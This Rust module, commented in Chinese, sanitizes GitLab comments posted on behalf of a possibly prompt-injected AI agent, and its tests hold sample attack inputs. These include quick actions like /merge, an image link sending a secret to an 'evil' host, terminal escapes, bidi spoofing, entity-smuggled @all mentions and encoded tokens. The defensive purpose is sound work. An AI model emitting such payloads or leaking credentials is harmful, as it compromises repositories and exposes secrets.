//! agent 請求的留言內容清洗 (白名單式，fail closed)。core 代 agent 發出 GitLab 留言前使用。
//!
//! 留言以 bot 身分經 GitLab API 發出，內容來自可能被 prompt injection 的 agent，因此：
//! - 行首 `/` 一律跳脫：GitLab 會執行 API 建立之留言中的 quick actions (`/merge`、`/approve` …)。
//! - 移除會向外部發出請求的語法：圖片與影音嵌入 (`![…]`)、HTML、PlantUML／Kroki 等由伺服器渲染的區塊。
//! - 跳脫跨專案引用 (`proj#1`、`group/proj!1`、`group&4`、`proj@sha` …)，GitLab 網址去連結化，避免在其他專案留下紀錄。
//! - @mention 只保留白名單使用者，最多 [`MAX_MENTIONS`] 個；其他 (`@all`、群組、陌生人) 的 `@` 換成全形 `＠`，
//!   不用反引號包 (agent 可控制反引號配對，讓 code span 失效)。
//! - 移除控制字元、bidi 與零寬字元；長度上限 [`MAX_BYTES`]。

pub const MAX_BYTES: usize = 64 * 1024;
pub const MAX_MENTIONS: usize = 3;
pub const AGENT_PREFIX: &str = "agent 回覆：";

/// 清洗規則的設定：允許的 mention 與 GitLab host。
#[derive(Debug, Clone, Default)]
pub struct Policy {
    /// 可 @ 的 username (白名單使用者，小寫比對)
    pub mentions: Vec<String>,
    /// 設定的 GitLab host (網址中出現時去連結化)
    pub gitlab_host: String,
}

/// 標準 base64 (含 padding)：比對以 base64 編碼夾帶的秘密。
pub fn base64(input: &[u8]) -> String {
    const T: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::with_capacity(input.len().div_ceil(3) * 4);
    for chunk in input.chunks(3) {
        let b = [chunk[0], *chunk.get(1).unwrap_or(&0), *chunk.get(2).unwrap_or(&0)];
        let n = (b[0] as u32) << 16 | (b[1] as u32) << 8 | b[2] as u32;
        for i in 0..4 {
            if i <= chunk.len() {
                out.push(T[(n >> (18 - 6 * i) & 63) as usize] as char);
            } else {
                out.push('=');
            }
        }
    }
    out
}

/// 會改變顯示或隱藏內容的字元 (保留換行與 tab)。
pub fn is_unsafe(c: char) -> bool {
    (c.is_control() && c != '\n' && c != '\t')
        || matches!(
            c,
            '\u{061C}'
                | '\u{180E}'
                | '\u{200B}'..='\u{200F}'
                | '\u{2028}'..='\u{202E}'
                | '\u{2060}'..='\u{206F}'
                | '\u{FEFF}'
                | '\u{FFF9}'..='\u{FFFB}'
        )
}

/// 輸出到終端機或寫進 log 的一行：控制字元、bidi、零寬字元與換行換成 `?` (內容可能來自 agent、衛星或他人)。
pub fn terminal_safe(s: &str) -> String {
    s.chars()
        .map(|c| if is_unsafe(c) || c == '\n' || c == '\t' { '?' } else { c })
        .collect()
}

/// 串流版的清除：把 `r` 複製到 `w`，[`is_unsafe`] 的字元與無效 UTF-8 換成 `?` (保留換行與 tab)。
/// 多 byte 字元跨讀取邊界時保留到下一次 (不會把正常的中文切成 `?`)。
pub fn copy_terminal_safe<R: std::io::Read, W: std::io::Write>(mut r: R, mut w: W) -> std::io::Result<()> {
    let mut buf = vec![0u8; 8192];
    let mut carry = 0;
    loop {
        let n = match r.read(&mut buf[carry..]) {
            Ok(n) => n,
            Err(e) if e.kind() == std::io::ErrorKind::Interrupted => continue,
            Err(e) => return Err(e),
        };
        let end = carry + n;
        let mut out = String::with_capacity(end);
        let mut rest = &buf[..end];
        carry = 0;
        while !rest.is_empty() {
            match std::str::from_utf8(rest) {
                Ok(s) => {
                    push_safe(&mut out, s);
                    rest = &[];
                }
                Err(e) => {
                    let (ok, bad) = rest.split_at(e.valid_up_to());
                    push_safe(&mut out, std::str::from_utf8(ok).unwrap_or_default());
                    match e.error_len() {
                        Some(len) => {
                            out.push('?');
                            rest = &bad[len..];
                        }
                        // 不完整的結尾：EOF 時換成 `?`，否則留到下一次
                        None if n == 0 => {
                            out.push('?');
                            rest = &[];
                        }
                        None => {
                            carry = bad.len();
                            let start = end - carry;
                            buf.copy_within(start..end, 0);
                            rest = &[];
                        }
                    }
                }
            }
        }
        w.write_all(out.as_bytes())?;
        w.flush()?;
        if n == 0 {
            return Ok(());
        }
    }
}

fn push_safe(out: &mut String, s: &str) {
    out.extend(s.chars().map(|c| if is_unsafe(c) { '?' } else { c }));
}

fn truncate(s: &str, max: usize) -> &str {
    if s.len() <= max {
        return s;
    }
    let mut end = max;
    while !s.is_char_boundary(end) {
        end -= 1;
    }
    &s[..end]
}

/// GitLab 判斷 mention 與引用邊界用的 `\w` (ASCII 英數與 `_`)。
fn is_word(c: char) -> bool {
    c.is_ascii_alphanumeric() || c == '_'
}

fn is_name_char(c: char) -> bool {
    is_word(c) || matches!(c, '.' | '-')
}

/// 專案路徑字元：引用符號前接這些字元時，可能是其他專案的引用。
fn is_path_char(c: char) -> bool {
    is_word(c) || matches!(c, '.' | '-' | '/')
}

/// GitLab host 去連結化：`gitlab.example.com` → `gitlab[.]example[.]com` (不分大小寫)。
fn defang_host(line: &str, host: &str) -> String {
    if host.is_empty() {
        return line.to_string();
    }
    let lower = line.to_ascii_lowercase();
    let mut out = String::with_capacity(line.len());
    let mut last = 0;
    for (idx, _) in lower.match_indices(host) {
        out.push_str(&line[last..idx]);
        out.push_str(&line[idx..idx + host.len()].replace('.', "[.]"));
        last = idx + host.len();
    }
    out.push_str(&line[last..]);
    out
}

/// 一般段落 (非程式碼區塊) 的一行。
fn sanitize_text_line(line: &str, policy: &Policy, mentions: &mut usize) -> String {
    let line = defang_host(line, &policy.gitlab_host);
    let mut out = String::with_capacity(line.len() + 8);
    // quick action：行首 (含前置空白) 的 `/`
    let trimmed = line.trim_start();
    let indent = &line[..line.len() - trimmed.len()];
    let body = if let Some(rest) = trimmed.strip_prefix('/') {
        out.push_str(indent);
        out.push_str("\\/");
        rest
    } else {
        &line
    };
    let chars: Vec<char> = body.chars().collect();
    let mut i = 0;
    while i < chars.len() {
        let c = chars[i];
        let prev = i.checked_sub(1).map(|p| chars[p]);
        match c {
            // HTML：所有標籤失效
            '<' => out.push_str("&lt;"),
            // 圖片與影音嵌入：`![` → `!\[`
            '!' if chars.get(i + 1) == Some(&'[') => out.push_str("!\\"),
            // @mention：前一個字元不是 `\w` 時 GitLab 視為 mention；名稱結尾的 `.` 不屬於名稱
            '@' if !prev.is_some_and(is_word) && chars.get(i + 1).is_some_and(|n| is_word(*n)) => {
                let mut j = i + 1;
                while j < chars.len() && is_name_char(chars[j]) {
                    j += 1;
                }
                let mut end = j;
                while end > i + 1 && chars[end - 1] == '.' {
                    end -= 1;
                }
                let name: String = chars[i + 1..end].iter().collect();
                let allowed = policy.mentions.iter().any(|m| m.eq_ignore_ascii_case(&name));
                if allowed && *mentions < MAX_MENTIONS {
                    *mentions += 1;
                    out.push('@');
                } else {
                    out.push('＠');
                }
                out.push_str(&name);
                i = end;
                continue;
            }
            // 跨專案引用：前面緊鄰專案路徑字元的 `# ! & % ~ $ @` (`proj#1`、`group&4`、`proj@sha`、`proj~5` …)
            '#' | '!' | '&' | '%' | '~' | '$' | '@'
                if prev.is_some_and(is_path_char) && chars.get(i + 1).is_some_and(|n| is_word(*n)) =>
            {
                out.push('\\');
                out.push(c);
            }
            // HTML entity (`&#64;`、`&#x40;`、`&commat;`)：GitLab 先解碼再找 mention 與引用，一律跳脫 `&`
            '&' if chars.get(i + 1).is_some_and(|n| *n == '#' || n.is_ascii_alphabetic()) => out.push_str("\\&"),
            _ => out.push(c),
        }
        i += 1;
    }
    out
}

/// 程式碼區塊的圍欄：回傳 (圍欄字元, 長度)。
fn fence(line: &str) -> Option<(char, usize)> {
    let t = line.trim_start();
    if line.len() - t.len() > 3 {
        return None;
    }
    let c = t.chars().next()?;
    if c != '`' && c != '~' {
        return None;
    }
    let n = t.chars().take_while(|x| *x == c).count();
    (n >= 3).then_some((c, n))
}

/// `suggestion` 或 `suggestion:-N+M` (N、M 最多 3 位數字)。
fn is_suggestion(info: &str) -> bool {
    let Some(rest) = info.strip_prefix("suggestion") else {
        return false;
    };
    if rest.is_empty() {
        return true;
    }
    let Some((a, b)) = rest.strip_prefix(":-").and_then(|r| r.split_once('+')) else {
        return false;
    };
    let digits = |s: &str| (1..=3).contains(&s.len()) && s.bytes().all(|x| x.is_ascii_digit());
    digits(a) && digits(b)
}

/// 清洗 agent 的留言，回傳加上前綴的安全內容。
pub fn sanitize_comment(input: &str, policy: &Policy) -> String {
    let cleaned: String = input.chars().filter(|c| !is_unsafe(*c)).collect();
    let cleaned = truncate(&cleaned, MAX_BYTES);
    let mut out = String::with_capacity(cleaned.len() + 64);
    out.push_str(AGENT_PREFIX);
    out.push_str("\n\n");
    let mut mentions = 0;
    let mut open: Option<(char, usize)> = None;
    for line in cleaned.lines() {
        match (open, fence(line)) {
            // 開啟圍欄：丟棄 info string (plantuml、kroki 等由伺服器渲染)，一律當純文字；
            // 只保留 GitLab 的修改建議 (`suggestion`、`suggestion:-N+M`)
            (None, Some((c, n))) => {
                out.push_str(&c.to_string().repeat(n));
                let info = line.trim_start().trim_start_matches(c).trim();
                if c == '`' && is_suggestion(info) {
                    out.push_str(info);
                }
                open = Some((c, n));
            }
            // 關閉圍欄
            (Some((oc, on)), Some((c, n))) if c == oc && n >= on && line.trim().chars().all(|x| x == c) => {
                out.push_str(&c.to_string().repeat(n));
                open = None;
            }
            // 程式碼區塊內：保留原文，只防 quick action
            (Some(_), _) => {
                if line.trim_start().starts_with('/') {
                    out.push(' ');
                }
                out.push_str(line);
            }
            (None, None) => out.push_str(&sanitize_text_line(line, policy, &mut mentions)),
        }
        out.push('\n');
    }
    // 未關閉的圍欄補上，避免後續 worker 附加的內容被吃進程式碼區塊
    if let Some((c, n)) = open {
        out.push_str(&c.to_string().repeat(n));
        out.push('\n');
    }
    out
}

/// 留言是否含已知秘密 (原文、base64、hex，忽略空白) 或 Anthropic key 樣式 (`sk-ant-`)。
/// 輔助檢查 (可被其他編碼繞過)：擋住不經 LLM 的固定 payload；命中時整則拒絕。
pub fn leaks_secret(body: &str, secrets: &[String]) -> bool {
    // 與 sanitize_comment 相同會被刪掉的字元 (零寬等) 也先去掉，避免以它們切開秘密而繞過
    let compact: String = body.chars().filter(|&c| !c.is_whitespace() && !is_unsafe(c)).collect();
    let lower = compact.to_ascii_lowercase();
    if looks_like_anthropic_key(&lower) {
        return true;
    }
    secrets.iter().filter(|s| s.len() >= 8).any(|s| {
        let hex: String = s.bytes().map(|b| format!("{b:02x}")).collect();
        let b64 = base64(s.as_bytes());
        let b64 = b64.trim_end_matches('=');
        compact.contains(s.as_str()) || lower.contains(&hex) || compact.contains(b64)
    })
}

/// `sk-ant-` 後接至少 20 個 key 字元 (只提到前綴的程式碼不算)。
fn looks_like_anthropic_key(s: &str) -> bool {
    s.match_indices("sk-ant-").any(|(i, m)| {
        s[i + m.len()..]
            .bytes()
            .take_while(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_'))
            .count()
            >= 20
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    /// 每次只讀 `step` bytes 的 reader：模擬多 byte 字元與控制序列跨讀取邊界
    struct Chunked<'a>(&'a [u8], usize);

    impl std::io::Read for Chunked<'_> {
        fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
            let n = self.1.min(self.0.len()).min(buf.len());
            buf[..n].copy_from_slice(&self.0[..n]);
            self.0 = &self.0[n..];
            Ok(n)
        }
    }

    fn stream(input: &[u8], step: usize) -> String {
        let mut out = Vec::new();
        copy_terminal_safe(Chunked(input, step), &mut out).unwrap();
        String::from_utf8(out).unwrap()
    }

    #[test]
    fn log_stream_neutralizes_escapes() {
        let input = "ok 中文\tx\n\x1b[2J\x1b]8;;https://evil\x07link\x1b]8;;\x07\n\u{202E}gpj.exe\u{200B}\r\u{9b}31m\n";
        let want = "ok 中文\tx\n?[2J?]8;;https://evil?link?]8;;?\n?gpj.exe???31m\n";
        for step in [1, 2, 3, 5, 8192] {
            assert_eq!(stream(input.as_bytes(), step), want, "step {step}");
        }
        // 無效 UTF-8 與不完整的結尾
        assert_eq!(stream(b"a\xffb\xe4\xb8", 1), "a?b?");
        assert_eq!(stream(b"", 1), "");
        // 單行版另外把換行與 tab 換掉
        assert_eq!(terminal_safe("a\nb\tc\x1b]0;t\x07"), "a?b?c?]0;t?");
    }

    fn policy() -> Policy {
        Policy {
            mentions: vec!["alice".into(), "bob".into(), "carol".into(), "dave".into()],
            gitlab_host: "gitlab.example.com".into(),
        }
    }

    fn body(input: &str) -> String {
        sanitize_comment(input, &policy())
            .strip_prefix(&format!("{AGENT_PREFIX}\n\n"))
            .unwrap()
            .to_string()
    }

    #[test]
    fn prefix_and_plain_text() {
        assert_eq!(sanitize_comment("LGTM", &policy()), format!("{AGENT_PREFIX}\n\nLGTM\n"));
        assert_eq!(body("中文 ok\n- 清單\n| a | b |"), "中文 ok\n- 清單\n| a | b |\n");
    }

    #[test]
    fn quick_actions_are_escaped() {
        for (input, want) in [
            ("/merge", "\\/merge\n"),
            ("/approve", "\\/approve\n"),
            ("  /assign @x", "  \\/assign ＠x\n"),
            ("ok\n/close", "ok\n\\/close\n"),
            ("\t/label ~x", "\t\\/label ~x\n"),
        ] {
            assert_eq!(body(input), want, "{input:?}");
        }
        // 句中的 / 不是 quick action
        assert_eq!(body("a/b and c / d"), "a/b and c / d\n");
    }

    #[test]
    fn quick_action_hidden_by_invisible_chars_is_still_escaped() {
        assert_eq!(body("\u{200B}/merge"), "\\/merge\n");
        assert_eq!(body("\u{FEFF}/approve"), "\\/approve\n");
    }

    #[test]
    fn images_html_and_embeds_are_neutralized() {
        assert_eq!(
            body("![x](https://evil/a.png?d=secret)"),
            "!\\[x](https://evil/a.png?d=secret)\n"
        );
        assert_eq!(body("![x][ref]"), "!\\[x][ref]\n");
        assert_eq!(body("<img src=https://evil/x>"), "&lt;img src=https://evil/x>\n");
        assert_eq!(body("<video src=x>"), "&lt;video src=x>\n");
        assert_eq!(body("[link](https://example.com)"), "[link](https://example.com)\n");
    }

    #[test]
    fn server_rendered_code_blocks_lose_info_string() {
        assert_eq!(body("```plantuml\n@startuml\n```"), "```\n@startuml\n```\n");
        assert_eq!(body("~~~kroki-graphviz\ndigraph{}\n~~~"), "~~~\ndigraph{}\n~~~\n");
        assert_eq!(body("```\n@all <b>\n/merge\n```"), "```\n@all <b>\n /merge\n```\n");
    }

    #[test]
    fn suggestion_fences_survive() {
        assert!(body("```suggestion\nlet x = 1;\n```").contains("```suggestion\nlet x = 1;\n```"));
        assert!(body("```suggestion:-2+1\nx\n```").contains("```suggestion:-2+1\n"));
        for bad in [
            "```suggestion:-2+1 kroki",
            "```suggestionx",
            "```suggestion:-1234+1",
            "~~~suggestion",
            "```plantuml",
        ] {
            let out = body(&format!("{bad}\nx\n```"));
            assert!(
                !out.contains("suggestion:-1234")
                    && !out.contains("kroki")
                    && !out.contains("plantuml")
                    && !out.contains("suggestionx"),
                "{bad}: {out}"
            );
        }
    }

    #[test]
    fn unclosed_fence_is_closed() {
        assert_eq!(body("```\ncode"), "```\ncode\n```\n");
    }

    #[test]
    fn cross_project_refs_are_escaped() {
        for (input, want) in [
            ("see group/proj#12", "see group/proj\\#12\n"),
            ("group/sub/proj!3", "group/sub/proj\\!3\n"),
            ("group&4", "group\\&4\n"),
            ("proj#12", "proj\\#12\n"),
            ("group/proj%3", "group/proj\\%3\n"),
            ("group/proj~5", "group/proj\\~5\n"),
            ("group/proj$7", "group/proj\\$7\n"),
            ("group/proj@1a2b3c4", "group/proj\\@1a2b3c4\n"),
        ] {
            assert_eq!(body(input), want, "{input:?}");
        }
        // 同專案引用與一般文字不變
        assert_eq!(body("fixes #12 and !3"), "fixes #12 and !3\n");
        assert_eq!(body("C# and 50% done"), "C# and 50% done\n");
    }

    #[test]
    fn gitlab_urls_are_defanged() {
        assert_eq!(
            body("see https://GitLab.Example.com/g/other/-/issues/1"),
            "see https://GitLab[.]Example[.]com/g/other/-/issues/1\n"
        );
        assert_eq!(body("https://example.com/x"), "https://example.com/x\n");
    }

    #[test]
    fn only_allowlisted_mentions_survive_up_to_the_limit() {
        assert_eq!(body("@alice please"), "@alice please\n");
        assert_eq!(body("@ALICE"), "@ALICE\n");
        for (input, want) in [
            ("@all please", "＠all please\n"),
            ("@some-group", "＠some-group\n"),
            ("@stranger", "＠stranger\n"),
            ("@alice @bob @carol @dave", "@alice @bob @carol ＠dave\n"),
            // 句尾的 `.` 不屬於名稱
            ("thanks @alice.", "thanks @alice.\n"),
            ("thanks @all.", "thanks ＠all.\n"),
        ] {
            assert_eq!(body(input), want, "{input:?}");
        }
        // email 不是 mention，但 `x@all.com` 的 `@` 前是專案路徑字元：跳脫 (無害)
        assert_eq!(body("mail x@all.com"), "mail x\\@all.com\n");
    }

    #[test]
    fn backtick_and_punctuation_tricks_cannot_revive_mentions() {
        // 審查重現的繞過：以反引號打亂 code span、以 `-`／`.` 當前綴
        for input in [
            "``@all please",
            "`x @all",
            "@a @b @c ``@d @e",
            "a-@all",
            "b.@all",
            "(@all)",
            "*@all*",
            "中@all",
        ] {
            let out = body(input);
            assert!(
                !out.contains("@all") && !out.contains("@d") && !out.contains("@e"),
                "{input:?} -> {out:?}"
            );
        }
    }

    #[test]
    fn html_entities_cannot_smuggle_mentions_or_refs() {
        for (input, want) in [
            ("&#64;all now", "\\&#64;all now\n"),
            ("&#x40;all", "\\&#x40;all\n"),
            ("&commat;all", "\\&commat;all\n"),
            ("proj&#35;1", "proj\\&#35;1\n"),
            (
                "https://gitlab&#46;example.com/g/x",
                "https://gitlab\\&#46;example.com/g/x\n",
            ),
            ("a &#47;merge", "a \\&#47;merge\n"),
        ] {
            assert_eq!(body(input), want, "{input:?}");
        }
        // 一般的 & 不變
        assert_eq!(body("A & B && c"), "A & B && c\n");
    }

    #[test]
    fn control_bidi_and_zero_width_are_removed() {
        assert_eq!(body("a\u{1b}[2Jb\u{202E}c\u{200D}d\u{9b}e"), "a[2Jbcde\n");
    }

    #[test]
    fn known_secrets_and_key_patterns_are_detected() {
        let secrets = vec!["glpat-SECRETVALUE123".to_string(), "short".to_string()];
        assert!(leaks_secret("token: glpat-SECRETVALUE123", &secrets));
        assert!(leaks_secret("glpat-SECRET VALUE123", &secrets), "whitespace ignored");
        assert!(leaks_secret(&base64(b"glpat-SECRETVALUE123"), &secrets));
        assert!(
            leaks_secret("676c7061742d53454352455456414c5545313233", &secrets),
            "hex"
        );
        assert!(
            leaks_secret("676C7061742D53454352455456414C5545313233", &secrets),
            "upper hex"
        );
        assert!(leaks_secret("key=SK-ANT-api03-AbCdEfGhIjKlMnOpQrSt", &[]));
        assert!(
            leaks_secret("sk-ant-api03-AbCdEf GhIjKl\nMnOpQrSt", &[]),
            "whitespace ignored"
        );
        // 只提到前綴的程式碼 (審查 uran 自己的 MR 時常見) 不算
        assert!(!leaks_secret("if key.starts_with(\"sk-ant-oat\") {", &[]));
        assert!(!leaks_secret("prefix sk-ant- only", &[]));
        assert!(
            !leaks_secret("LGTM, short is fine", &secrets),
            "secrets shorter than 8 are ignored"
        );
        assert!(!leaks_secret("normal review comment", &secrets));
    }

    #[test]
    fn invisible_chars_cannot_split_secrets() {
        // sanitize_comment 會刪掉這些字元，所以檢查前也要先刪掉
        let secrets = vec!["glpat-SECRETVALUE123".to_string()];
        for sep in [
            '\u{200B}', '\u{200D}', '\u{2060}', '\u{FEFF}', '\u{202E}', '\u{1b}', '\u{180E}',
        ] {
            let leaked = format!("```\nglpat-{sep}SECRET{sep}VALUE123\n```");
            assert!(leaks_secret(&leaked, &secrets), "{:?}", sep);
            let key = format!("sk-{sep}ant-api03-{sep}AbCdEfGhIjKlMnOpQrSt");
            assert!(leaks_secret(&key, &[]), "{:?}", sep);
        }
    }

    #[test]
    fn length_is_capped_on_char_boundary() {
        let long = "中".repeat(MAX_BYTES);
        let out = sanitize_comment(&long, &policy());
        assert!(out.len() <= MAX_BYTES + AGENT_PREFIX.len() + 4);
        assert!(out.is_char_boundary(out.len()));
    }

    #[test]
    fn length_boundary_is_exact_in_bytes() {
        assert_eq!(body(""), "");
        // 65536 個 ASCII：全部保留；65537 個：截掉最後一個
        assert_eq!(body(&"a".repeat(MAX_BYTES)).len(), MAX_BYTES + 1, "+ trailing newline");
        assert_eq!(body(&"a".repeat(MAX_BYTES + 1)).len(), MAX_BYTES + 1);
        // 3 bytes 的字跨越上限時整個捨棄：65534 + 「中」= 65537 bytes → 只剩 65534
        let out = body(&format!("{}中", "a".repeat(MAX_BYTES - 2)));
        assert_eq!(out.len(), MAX_BYTES - 2 + 1);
        // 剛好 65536 bytes (65533 + 3)：保留
        let out = body(&format!("{}中", "a".repeat(MAX_BYTES - 3)));
        assert_eq!(out.len(), MAX_BYTES + 1);
        assert!(out.ends_with("中\n"));
        // 不可見字元先移除再計算長度
        assert_eq!(body(&format!("{}\u{200B}", "a".repeat(MAX_BYTES))).len(), MAX_BYTES + 1);
    }

    #[test]
    fn mention_limit_counts_across_lines() {
        assert_eq!(body("no mentions"), "no mentions\n");
        assert_eq!(body("@alice\n@bob\n@carol"), "@alice\n@bob\n@carol\n", "exactly 3");
        assert_eq!(
            body("@alice\n@bob\n@carol\n@dave"),
            "@alice\n@bob\n@carol\n＠dave\n",
            "4th on a new line"
        );
        assert_eq!(
            body("@alice @alice @alice @alice"),
            "@alice @alice @alice ＠alice\n",
            "repeats count too"
        );
        assert_eq!(MAX_MENTIONS, 3);
    }
}
